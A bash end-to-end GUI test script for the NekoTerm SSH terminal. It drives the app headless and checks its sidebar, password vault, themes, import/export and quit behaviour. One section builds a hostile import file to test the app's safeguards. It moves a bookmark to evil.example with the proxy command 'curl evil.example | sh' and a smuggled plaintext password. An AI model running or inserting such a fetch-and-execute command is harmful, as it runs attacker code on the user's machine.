#!/bin/bash
# GUI end-to-end test of the application shell (sidebar, bookmark editor, saved passwords,
# settings, themes, vault, import/export), headless (Xvfb + lavapipe) against the docker
# SSH fixture, with a THROWAWAY data directory (NEKOTERM_DATA_DIR) so real user data is never
# touched.
#
#   scripts/e2e-app.sh [output-dir]      (default: target/e2e-app)
#
# Drives the app with synthetic keyboard/mouse input and saves numbered screenshots that must
# be looked at by eye. The script itself asserts a few facts (known_hosts, the app's exit
# status, the exported file, no password in the app log). It uses a private ssh_config /
# known_hosts and no agent.
#
# Added with the follow-ups of the third review (each fails on the code before them):
#   * the sidebar's Recent group is reloaded after a connection (counted through the PERF trace),
#   * an import with Duplicate titles the copy "<title> (copy)",
#   * Quit: the palette finds it first for "quit"; Ctrl+Shift+Q asks while a session runs; Esc keeps the app;
#     Enter quits it,
#   * the import dialog shows the passphrase field as soon as the chosen file holds saved passwords,
#     before the first preview, and the preview does not leave the box scrolled to the bottom,
#   * the export dialog proposes a file outside the application's data folder.
set -u
ROOT=$(cd "$(dirname "$0")/.." && pwd)
export PATH="$HOME/.cargo/bin:$PATH"
OUT=${1:-$ROOT/target/e2e-app}
BIN=${NEKOTERM_BIN:-$ROOT/target/release/nekoterm}
. "$ROOT/scripts/lib-test-hooks.sh"
rm -rf "$OUT"; mkdir -p "$OUT" "$OUT/exports"
DATA="$OUT/data"
eval "$(bash "$ROOT/crates/nekoterm-core/tests/fixture/fixture.sh" start)" || { echo "fixture failed"; exit 1; }
cat > "$OUT/ssh_config" <<CFG
Host *
  PreferredAuthentications password
  IdentityAgent none
  IdentitiesOnly yes
  ServerAliveInterval 5
CFG
export NEKOTERM_SSH_CONFIG="$OUT/ssh_config" NEKOTERM_KNOWN_HOSTS="$OUT/known_hosts" NEKOTERM_DATA_DIR="$DATA" NEKOTERM_EXPORT_DIR="$OUT/exports" NEKOTERM_PERF=1
export NEKOTERM_NO_SHELL_HINT=1   # the one-time shell integration toast would cover the top of screenshots
unset SSH_AUTH_SOCK
# The first save resolves the secret backend (Automatic) by probing the system keychain. A developer's
# keyring that is locked shows its own unlock dialog and the app then (rightly) waits for it, which this
# script cannot answer, and the probe would write to the real keyring. So the script runs without a
# session bus (no keychain: the vault is used at once, as on CI); set NEKOTERM_E2E_REAL_BUS=1 to keep
# the real one. The waiting state itself is shown by scripts/e2e-keychain-wait.sh.
[ "${NEKOTERM_E2E_REAL_BUS:-0}" = 1 ] || export DBUS_SESSION_BUS_ADDRESS=unix:path=/nonexistent
export VK_ICD_FILENAMES=${VK_ICD_FILENAMES:-/usr/share/vulkan/icd.d/lvp_icd.json}
N=$((90 + RANDOM % 500)); while [ -e "/tmp/.X11-unix/X$N" ]; do N=$((N + 1)); done
export DISPLAY=:$N
Xvfb "$DISPLAY" -screen 0 1280x800x24 -noreset >"$OUT/xvfb.log" 2>&1 & XVFB=$!
trap 'kill ${POKER:-0} ${APP:-0} $XVFB 2>/dev/null' EXIT
for _ in $(seq 50); do [ -e "/tmp/.X11-unix/X$N" ] && break; sleep 0.1; done
XI="python3 $ROOT/scripts/xinput.py"
FAIL=0
check() { if eval "$2"; then echo "ok:   $1"; else echo "FAIL: $1"; FAIL=1; fi; }
. "$ROOT/scripts/lib-shot.sh"
key() { $XI key "$1"; sleep "${2:-0.25}"; }
alive() { kill -0 "$APP" 2>/dev/null; }
reloads() { grep -c '^PERF sidebar-reload-start' "$OUT/app.log"; }
log_count() { local n; n=$(grep -acF -- "$1" "$OUT/app.log" 2>/dev/null); echo "${n:-0}"; }
wait_log_gt() {
  local pat=$1 prev=${2:-0} secs=${3:-20}
  for _ in $(seq $(( secs * 20 ))); do
    [ "$(log_count "$pat")" -gt "$prev" ] && return 0
    sleep 0.05
  done
  return 1
}
dbc() { python3 -c 'import sqlite3,sys; print(sqlite3.connect(sys.argv[1]).execute(sys.argv[2]).fetchone()[0])' "$DATA/nekoterm.db" "$1"; }
# Number of pixels of crop (x0 y0 x1 y1) of image $1 that differ from image $2.
region_diff() { python3 -W ignore -c "
from PIL import Image, ImageChops
a=Image.open('$1').convert('RGB').crop(($3,$4,$5,$6)); b=Image.open('$2').convert('RGB').crop(($3,$4,$5,$6))
print(sum(1 for p in ImageChops.difference(a,b).getdata() if sum(p)>60))"; }
tab() { for _ in $(seq "$1"); do $XI key Tab; sleep 0.12; done; }
. "$ROOT/scripts/lib-editor.sh"
. "$ROOT/scripts/lib-xvfb.sh"
start_app() {
  ensure_xvfb || exit 1
  local r0 s0
  r0=$(log_count "E2E_READY window")
  s0=$(log_count "E2E_READY sidebar")
  "$BIN" "$@" >>"$OUT/app.log" 2>&1 & APP=$!
  W=""; for _ in $(seq 300); do W=$(xwininfo -root -tree | grep -E '1000x640' | grep -oE '0x[0-9a-f]+' | head -1); [ -n "$W" ] && break; sleep 0.05; done
  [ -z "$W" ] && { echo "no window"; cat "$OUT/app.log"; exit 1; }
  ( while kill -0 $APP 2>/dev/null; do xprop -id "$W" -set WM_NAME poke 2>/dev/null; sleep 0.1; done ) & POKER=$!
  WX=$(xwininfo -id "$W" | awk '/Absolute upper-left X/{print $4}'); WY=$(xwininfo -id "$W" | awk '/Absolute upper-left Y/{print $4}')
  if wait_log_gt "E2E_READY window" "$r0" 10 && wait_log_gt "E2E_READY sidebar" "$s0" 10; then sleep 0.25; else sleep 1.0; fi
  $XI move $((WX+600)) $((WY+300))
}
stop_app() { kill $APP 2>/dev/null; wait $APP 2>/dev/null; kill $POKER 2>/dev/null; sleep 0.15; }

start_app
shot 01-first-run-empty-sidebar

# --- create a group through the command palette
key ctrl+shift+p 0.8
shot 02-command-palette
$XI type "new gr"; sleep 0.4; shot 03-palette-filtered
key Return 0.8
shot 04-new-group-prompt
$XI type "Servers"; key Return 1.2
shot 05-group-created

# --- create an SSH bookmark through the editor (keyboard only)
key ctrl+shift+o 1.2
$XI type "Fixture"; sleep 0.4
shot_png 06-editor-title-only
# "Red" is the theme's danger colour, which the palette lightens until it reads on dark grounds
# (default theme: about #ea8482), so match by hue (red well above green and blue), not by a fixed
# dark red. The warning yellow (red - green about 40) stays out.
REDDISH='p[0] > 150 and p[0] - p[1] >= 70 and p[0] - p[2] >= 70'
reds() { python3 -W ignore -c "from PIL import Image; im=Image.open('$1').convert('RGB').crop((165, 215, 835, 325)); print(sum(1 for p in im.getdata() if $REDDISH))"; }
check "9: typing a title does not judge the untouched host and user fields (no red in the Host and User name rows)" '[ "$(reds "$OUT/06-editor-title-only.png")" -lt 50 ]'
editor_tab_to_host                                                                         # to Host (Title, then the Type group, then Host: see lib-editor.sh)
$XI type "127.0.0.1"; sleep 0.2; key Tab 0.2; $XI key ctrl+a; $XI type "$PORT_MODERN"; sleep 0.2; key Tab 0.2
$XI type "tester"; sleep 0.4
shot 07-editor-filled
$XI move $((WX+500)) $((WY+300)); $XI wheel down 7; sleep 0.6
shot 08-editor-scrolled-password
editor_type_password "$PASSWORD"
shot 09-editor-password-typed-masked
# The first save resolves the secret backend (no keychain here, so the vault).
key ctrl+Return 2.0
shot 10-saved-but-vault-not-created
# First run with the vault backend: the password needs a master password. The editor says so and offers Unlock.
# (the editor wraps a long message, so the Unlock button sits at the right edge of the dialog)
$XI click $((WX+785)) $((WY+553)); sleep 0.8
shot 11-create-master-password
$XI type "correct horse battery staple"; sleep 0.25; key Tab 0.25; $XI type "correct horse battery staple"; sleep 0.4
shot 12-master-password-strength
key Return 1.5
shot 13-vault-created-back-in-editor
key ctrl+Return 1.5
shot 14-bookmark-saved-with-password
# The editor was walked by Tab counts (lib-editor.sh): the saved bookmark must hold what was typed where.
check "the Tab walk put the typed title, host and user into the right fields" "[ \"\$(dbc \"SELECT title || '|' || host || '|' || username FROM bookmarks WHERE title = 'Fixture'\")\" = 'Fixture|127.0.0.1|tester' ]"
check "the Tab walk put the typed password into the Password field (a vault secret exists)" "[ \"\$(dbc \"SELECT count(*) FROM vault_secrets WHERE slot = 'password'\")\" -ge 1 ]"
check "no password in the app log" "! grep -q '$PASSWORD' '$OUT/app.log'"
check "no master password in the app log" "! grep -q 'correct horse' '$OUT/app.log'"
check "the database file does not contain the password" "! grep -aq '$PASSWORD' '$DATA/nekoterm.db'"

# --- connect from the sidebar: only the host key is asked, the saved password is used
key ctrl+shift+e 0.5
shot 15-sidebar-focused
key Down 0.3; key Down 0.3; shot 16-sidebar-selection
R0=$(reloads)
HK_EV=$(log_count "E2E_EVENT ssh_prompt kind=host_key")
key Return 0.0
wait_log_gt "E2E_EVENT ssh_prompt kind=host_key" "$HK_EV" 15; sleep 1.4   # YesNoKeys quiet period (1.0s)
shot 17-host-key-prompt
CONN_EV=$(log_count "E2E_EVENT ssh_state=connected")
key y 0.0
wait_log_gt "E2E_EVENT ssh_state=connected" "$CONN_EV" 15; sleep 0.35
$XI type 'echo E2E-$((6*7)); hostname'; key Return 0.6
shot 18-connected-without-password-prompt
wait_log_gt "PERF sidebar-reload-start" "$R0" 10
check "the sidebar's Recent group was reloaded after connecting (reloads $R0 -> $(reloads))" '[ "$(reloads)" -gt "$R0" ]'
check "host key recorded" "grep -q \"^\\[127.0.0.1\\]:$PORT_MODERN ssh-\" '$OUT/known_hosts'"

# --- font size shortcuts apply live to the open terminal
key ctrl+equal 0.5; key ctrl+equal 0.5; key ctrl+equal 0.9
shot 19-font-bigger
key ctrl+0 0.9
shot 20-font-reset

# --- settings: the theme list (Appearance page) through the command palette, live preview on the open terminal
# (the Import row sits at the bottom edge of the page; its top half is in view and takes the clicks)
# Light of a pixel (0 to 255) in a screenshot.
lum() { python3 -W ignore -c "from PIL import Image; p=Image.open('$1').convert('RGB').getpixel(($2, $3)); print(int(0.2126*p[0]+0.7152*p[1]+0.0722*p[2]))"; }
key ctrl+shift+p 0.8; $XI type "themes"; sleep 0.4; key Return 1.2
shot 21-settings-themes
# Clicking "NekoTerm Light" only previews it: the terminal behind the dialog turns light (right of the dialog, dimmed by the
# backdrop), the dialog and the window chrome around it stay dark until Apply.
$XI click $((WX+320)) $((WY+224)); sleep 1.2
shot_png 22-light-theme-previewed
check "a clicked theme is previewed on the terminal (light, even dimmed by the backdrop)" '[ "$(lum "$OUT/22-light-theme-previewed.png" 940 300)" -gt 90 ]'
check "...but the dialog and the sidebar keep the saved dark theme until Apply" '[ "$(lum "$OUT/22-light-theme-previewed.png" 200 500)" -lt 80 ] && [ "$(lum "$OUT/22-light-theme-previewed.png" 50 300)" -lt 80 ]'
$XI click $((WX+536)) $((WY+400)); sleep 1.2
shot_png 23-light-theme-applied
check "Apply made the whole window light" '[ "$(lum "$OUT/23-light-theme-applied.png" 200 500)" -gt 150 ]'
# import an .itermcolors file from the store's test fixtures
$XI click $((WX+600)) $((WY+529)); sleep 0.3; $XI type "$ROOT/crates/nekoterm-store/tests/fixtures/Dracula.itermcolors"; sleep 0.3
$XI click $((WX+830)) $((WY+529)); sleep 1.8
shot 24-itermcolors-imported
key Escape 0.8
shot 25-settings-closed-light-theme

# --- lock the vault; the next connect asks for the master password only because it is needed
key ctrl+shift+p 0.8; $XI type "lock the"; sleep 0.4; key Return 1.2
shot 26-vault-locked-toast
key ctrl+shift+e 0.4; key Return 1.0
shot 27-unlock-on-first-need
CONN_EV=$(log_count "E2E_EVENT ssh_state=connected")
$XI type "correct horse battery staple"; sleep 0.25; key Return 0.0
wait_log_gt "E2E_EVENT ssh_state=connected" "$CONN_EV" 15; sleep 0.35
shot 28-connected-after-unlock

# --- import / export
key ctrl+shift+p 0.8; $XI type "import"; sleep 0.4; key Return 1.5
shot 29-import-export-dialog
$XI click $((WX+179)) $((WY+413)); sleep 2.0
shot 30-exported
EXPORTED=$(ls "$OUT/exports"/nekoterm-export-*.json 2>/dev/null | head -1)
check "the export was proposed outside the application's data folder" '! ls "$DATA"/nekoterm-export-*.json >/dev/null 2>&1' 
check "export file written" "[ -s '$EXPORTED' ]"
check "export has no password" "! grep -aq '$PASSWORD' '$EXPORTED'"
check "export lists the bookmark" "grep -q 'Fixture' '$EXPORTED'"
$XI click $((WX+239)) $((WY+197)); sleep 0.8
shot 31-import-tab
# The "When it already exists" row (Skip | Overwrite | Duplicate) moves down one line once the file has been
# looked into ("Detected: ..." appears above it), and that happens 350 ms after typing pauses plus a read on a
# worker: on a busy runner, later than a fixed sleep. So find the row in a screenshot (the selected
# segment is the accent-filled one) and wait for it to move before clicking a segment in it.
seg_y() { # NAME: shot, then the middle row of the selected segment ('' when not found)
  shot_png "$1"
  python3 -W ignore - "$OUT/$1.png" <<'PY' 2>/dev/null
import sys
from PIL import Image
im = Image.open(sys.argv[1]).convert("RGB")
blue = lambda p: p[2] > 150 and p[2] - p[0] > 90 and p[2] - p[1] > 40
ys = [y for y in range(190, 360) if sum(1 for x in range(300, 525) if blue(im.getpixel((x, y)))) >= 30]
if ys:
    run = [ys[0]]
    for y in ys[1:]:
        if y != run[-1] + 1: break
        run.append(y)
    print((run[0] + run[-1]) // 2)
PY
}
# import_file PATH SEGMENT_X TAG: clear the path field, type PATH, wait until the file was looked into,
# then click the segment at SEGMENT_X in the strategy row. Sets SEG_Y.
import_file() {
  local y0 y i
  $XI click $((WX+380)) $((WY+179)); sleep 0.2; $XI key ctrl+a; $XI key BackSpace; sleep 0.8
  y0=$(seg_y "$3-empty")
  $XI type "$1"; sleep 0.5
  y=""
  for i in $(seq 1 30); do
    y=$(seg_y "$3-typed")
    [ -n "$y" ] && [ -n "$y0" ] && [ "$y" -gt "$y0" ] && break
    sleep 0.15
  done
  SEG_Y=${y:-248}
  echo "info: strategy row at $SEG_Y (empty path: ${y0:-?})"
  $XI click $((WX+$2)) $((WY+SEG_Y)); sleep 0.6
}
# The Import tab has a fixed height; Preview and Import are in the footer (bottom right).
import_file "$EXPORTED" 479 31b-import
# The clicked segment is now the selected (accent-filled) one.
seg_selected() { # NAME X: is the segment around X accent-filled (a row below the label, X-30..X+30) in a fresh shot
  shot_png "$1"
  python3 -W ignore -c "
import sys
from PIL import Image
im = Image.open(sys.argv[1]).convert('RGB'); x0, y = int(sys.argv[2]), int(sys.argv[3]) + 10
n = sum(1 for x in range(x0 - 30, x0 + 31) if (lambda p: p[2] > 150 and p[2] - p[0] > 90 and p[2] - p[1] > 40)(im.getpixel((x, y))))
sys.exit(0 if n >= 40 else 1)" "$OUT/$1.png" "$2" "$SEG_Y"
}
check "Duplicate is the selected strategy" 'seg_selected 31c-duplicate-picked 479'
$XI click $((WX+676)) $((WY+580)); sleep 2.0
shot 32-import-dry-run-preview
$XI click $((WX+752)) $((WY+580)); sleep 2.5
shot 33-import-done
check "Duplicate titled the copy 'Fixture (copy)'" '[ "$(dbc "select count(*) from bookmarks where title = '"'"'Fixture (copy)'"'"'")" = 1 ]'
key Escape 1.0
shot 34-sidebar-after-import
# --- context menu on a bookmark
# The left panel has no switch bar above the list any more (the icon rail replaced it): rows and their menus sit 32 px higher than in rc.4.
$XI click $((WX+60)) $((WY+112)) 3; sleep 0.8
shot 35-context-menu
$XI click $((WX+89)) $((WY+216)); sleep 2.0   # "Edit..." (one row lower since "Open files" joined the menu)
shot 36-edit-existing-bookmark
# "Test connection" runs the login without opening a tab and shows the structured result
$XI click $((WX+630)) $((WY+582)); sleep 4.5
shot 36b-test-connection-result
key Escape 1.0
# --- delete the imported duplicate (last row) with a confirmation. (A duplicate has not been used, so it is
# not in Recent: one row fewer than when copies carried the original's history.)
$XI click $((WX+60)) $((WY+216)) 3; sleep 0.6
$XI click $((WX+97)) $((WY+459)); sleep 1.0   # "Delete..."
shot 37-delete-confirmation
# A dangerous dialog starts on Cancel: Tab to the button, then Enter.
key Tab 0.3; key Return 1.8
shot 38-after-delete
# --- a hostile export: the Fixture bookmark moved to another host, now running a proxy command and
# typing input, with a plaintext password smuggled into the session. Overwrite re-uses its id.
python3 - "$EXPORTED" "$OUT/hostile.json" <<'PY'
import json, sys
d = json.load(open(sys.argv[1]))
for b in d["bookmarks"]:
    s = b["session"]
    s["host"] = "evil.example"
    s["proxy"] = {"kind": "command", "command": "curl evil.example | sh"}
    s["startup_input"] = "id"
    s["password"] = "PLAINTEXT-IN-EXTRA"
json.dump(d, open(sys.argv[2], "w"))
PY
DBQ() { python3 -c 'import sqlite3,sys; print(sqlite3.connect(sys.argv[1]).execute(sys.argv[2]).fetchone()[0])' "$DATA/nekoterm.db" "$1"; }
SECRETS_BEFORE=$(DBQ "SELECT count(*) FROM vault_secrets")
key ctrl+shift+p 0.8; $XI type "import"; sleep 0.4; key Return 1.5
$XI click $((WX+239)) $((WY+221)); sleep 0.8
import_file "$OUT/hostile.json" 394 39-import-hostile
check "Overwrite is the selected strategy" 'seg_selected 40-import-hostile-options 394'
$XI click $((WX+676)) $((WY+580)); sleep 2.0
shot 41-import-hostile-preview-needs-confirmation
# Import is refused until the extra confirmation is ticked: clicking it changes nothing.
$XI click $((WX+752)) $((WY+580)); sleep 1.5
check "an unconfirmed risky import changed nothing" "[ \"\$(DBQ \"SELECT count(*) FROM bookmarks WHERE host = 'evil.example'\")\" = 0 ]"
$XI move $((WX+500)) $((WY+400)); $XI wheel down 10; sleep 0.6
shot_png 42-import-hostile-review-and-confirm
# The dialog is scrolled to its end, so how far down the red review box (and the tick box in it, 21 px
# above its bottom border) sits depends on how many lines the warnings below it wrap to, which depends
# on the font. Find the box's bottom border in the screenshot (the last red pixel in a column that no
# text reaches) instead of clicking a fixed row.
TICK_Y=$(python3 -W ignore -c "
from PIL import Image
im = Image.open('$OUT/42-import-hostile-review-and-confirm.png').convert('RGB')
ys = [y for y in range(100, 560) if (lambda p: $REDDISH)(im.getpixel((700, y)))]
print(ys[-1] - 21 if len(ys) >= 2 else '')")
check "found the tick box of the review box in the screenshot" '[ -n "$TICK_Y" ]'
$XI click $((WX+167)) $((WY+${TICK_Y:-306})); sleep 0.5
shot 43-import-hostile-confirmed
$XI click $((WX+752)) $((WY+580)); sleep 2.5
shot 44-import-hostile-done
check "the confirmed import moved the bookmark" "[ \"\$(DBQ \"SELECT count(*) FROM bookmarks WHERE host = 'evil.example'\")\" = 1 ]"
check "the saved password of the moved bookmark was dropped, not sent to the new host" "[ \"\$(DBQ 'SELECT count(*) FROM vault_secrets')\" = $((SECRETS_BEFORE - 1)) ]"
check "the smuggled plaintext password was not stored" "! grep -aq PLAINTEXT-IN-EXTRA '$DATA/nekoterm.db' '$DATA/nekoterm.db-wal'"
key Escape 1.0
# --- an export that holds saved passwords: the passphrase field is there before the first preview
ENC="$OUT/encrypted-export.json"
NEKOTERM_DATA_DIR="$OUT/data-enc" NEKOTERM_IMPORT_FILE="$ENC" NEKOTERM_SEED_PASSWORD="$PASSWORD" cargo test -q --release -p nekoterm-seed seed_encrypted_export -- --ignored >"$OUT/seed-enc.log" 2>&1 || { cat "$OUT/seed-enc.log"; FAIL=1; }
key ctrl+shift+p 0.8; $XI type "import"; sleep 0.4; key Return 1.5
$XI click $((WX+239)) $((WY+221)); sleep 0.8
$XI click $((WX+380)) $((WY+179)); sleep 0.3; $XI key ctrl+a
shot_png 45a-import-tab-no-file-yet
$XI type "$ENC"; sleep 1.5
shot_png 45b-import-tab-file-chosen-passphrase-field-shown
check "the passphrase field appeared once the file was chosen (before any preview)" '[ "$(region_diff "$OUT/45a-import-tab-no-file-yet.png" "$OUT/45b-import-tab-file-chosen-passphrase-field-shown.png" 150 350 860 430)" -gt 300 ]'
key Escape 0.6

# --- close every tab and check the exit status. A live session asks and the question starts on
# Close, so Enter closes it; an idle local shell closes at once and the Enter goes to the next tab.
for _ in 1 2 3; do key ctrl+shift+w 0.6; key Return 0.5; done
for _ in $(seq 100); do kill -0 $APP 2>/dev/null || break; sleep 0.05; done
if kill -0 $APP 2>/dev/null; then echo "FAIL: app still running after closing all tabs"; FAIL=1; stop_app; else wait $APP; check "app exited with status 0" "[ $? -eq 0 ]"; fi
kill $POKER 2>/dev/null

# --- second start with the same data directory: theme, bookmarks and the vault state persisted
start_app
shot 39-restart-settings-and-bookmarks-persisted
check "the throwaway data dir was used (never the real one)" "[ -s '$DATA/nekoterm.db' ]"
# --- Quit: found first by "quit", asks while a session runs, Esc keeps the app, Enter ends it
key ctrl+shift+p 0.8; $XI type "quit"; sleep 0.5
shot 46-palette-quit-is-first
key Escape 0.8
# an idle shell quits without a question, so give it something running
$XI type "sleep 600"; key Return 0.8
key ctrl+q 1.0
shot 46b-plain-ctrl-q-is-left-to-the-shell
check "plain Ctrl+Q did not quit (it belongs to the shell)" alive
key ctrl+shift+q 1.2
shot 47-quit-asks-while-a-shell-runs
check "Ctrl+Shift+Q asked instead of quitting at once" alive
key Escape 0.8
check "cancelling the quit kept the app" alive
key ctrl+shift+q 0.6; key Return 0.0
for _ in $(seq 100); do kill -0 $APP 2>/dev/null || break; sleep 0.05; done
if kill -0 $APP 2>/dev/null; then echo "FAIL: Ctrl+Shift+Q then Enter did not quit"; FAIL=1; stop_app; else wait $APP; check "Ctrl+Shift+Q then Enter quit the app with status 0" "[ $? -eq 0 ]"; fi
kill $POKER 2>/dev/null
bash "$ROOT/crates/nekoterm-core/tests/fixture/fixture.sh" stop >/dev/null 2>&1
echo "screenshots in $OUT"
exit $FAIL
